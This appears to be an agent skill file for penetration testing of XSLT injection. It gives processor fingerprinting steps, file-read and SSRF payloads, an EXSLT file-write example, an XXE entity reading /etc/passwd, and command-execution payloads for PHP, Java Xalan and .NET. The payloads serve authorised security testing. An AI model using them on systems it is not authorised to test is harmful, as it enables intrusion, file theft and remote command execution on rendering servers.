---
name: xslt-injection
description: "XSLT injection testing. Use when an app transforms XML with an attacker-influenced XSL stylesheet (reports, document rendering) — file read, SSRF, file write, RCE."
metadata:
  user-invocable: "true"
---

# XSLT Injection

## Shortcut
First fingerprint the processor (`system-property('xsl:vendor')`). Then pick the technique for that engine: `document()` for SSRF and XML files, `unparsed-text()` or `php:function` for other files, EXSLT for file write, and processor extensions for RCE — PHP (`php:function`), Java (Xalan/Saxon `Runtime.exec`), or .NET (`msxsl:script`). Also test plain XXE in the stylesheet.

## Detection
- Inject `<xsl:value-of select="system-property('xsl:vendor')"/>` — the output reveals libxslt/Xalan/Saxon/.NET, which dictates the RCE path.
- `document()` reads only XML: `/etc/passwd` gives an error. The error helps: "parse error" means the file is there, "not found" or "failed to load" that it may not be.
- `<xsl:include href="http://YOURS/"/>` at the top of the stylesheet is fetched while it loads: try it if `document()` is blocked.

## Payloads
Fingerprint:
```xml
<xsl:value-of select="system-property('xsl:vendor')"/>
<xsl:value-of select="system-property('xsl:version')"/>
```
File read / SSRF:
```xml
<xsl:value-of select="unparsed-text('file:///etc/hostname')"/>        <!-- XSLT 2.0 and later: Saxon -->
<xsl:value-of select="php:function('file_get_contents','/etc/hostname')" xmlns:php="http://php.net/xsl"/>   <!-- PHP with registerPHPFunctions -->
<xsl:copy-of select="document('/PATH/web.xml')"/>                     <!-- XML files only -->
<xsl:copy-of select="document('http://127.0.0.1:8080/page.xhtml')"/>  <!-- answers in XML only, but the call goes out -->
```
File write (EXSLT; PHP refuses it by default). Lab only:
```xml
<xsl:stylesheet xmlns:exsl="http://exslt.org/common" extension-element-prefixes="exsl" ...>
 <xsl:template match="/"><exsl:document href="/tmp/osm-q7x.txt" method="text">q7x</exsl:document></xsl:template>
</xsl:stylesheet>
```
RCE by engine:
```xml
<!-- PHP (registerPHPFunctions) -->
<xsl:value-of select="php:function('system','id')" xmlns:php="http://php.net/xsl"/>
<!-- Java (Xalan) -->
<xsl:value-of select="rt:exec(rt:getRuntime(),'id')" xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime"/>
<!-- .NET Framework only, and off by default like document() there -->
<msxsl:script implements-prefix="u" language="C#"><![CDATA[public string x(){System.Diagnostics.Process.Start("cmd.exe","/c id");return"";}]]></msxsl:script>
```
XXE in the stylesheet:
```xml
<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]> ... &e;
```

## Bypasses
- Processor-specific: if `php:function` is off, try `document()`/EXSLT/XXE; match the technique to the fingerprinted vendor.

## Escalation & Impact
- Commands on the rendering server (PHP, Java, .NET), files read, SSRF.

## Proof
- The vendor's name, then `/etc/hostname` or the line of `id`. In Java `Runtime.exec` shows only `Process[pid=...]`: that is the sign that it ran.

## Do not report
- The tags shown or ignored. The vendor's name alone, if you are meant to upload stylesheets.

## Tools
- Burp Repeater; no dedicated tool — technique is manual per engine.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSLT%20Injection
- https://www.agarri.fr/blog/archives/2012/07/02/from_xslt_code_execution_to_meterpreter_shells/index.html
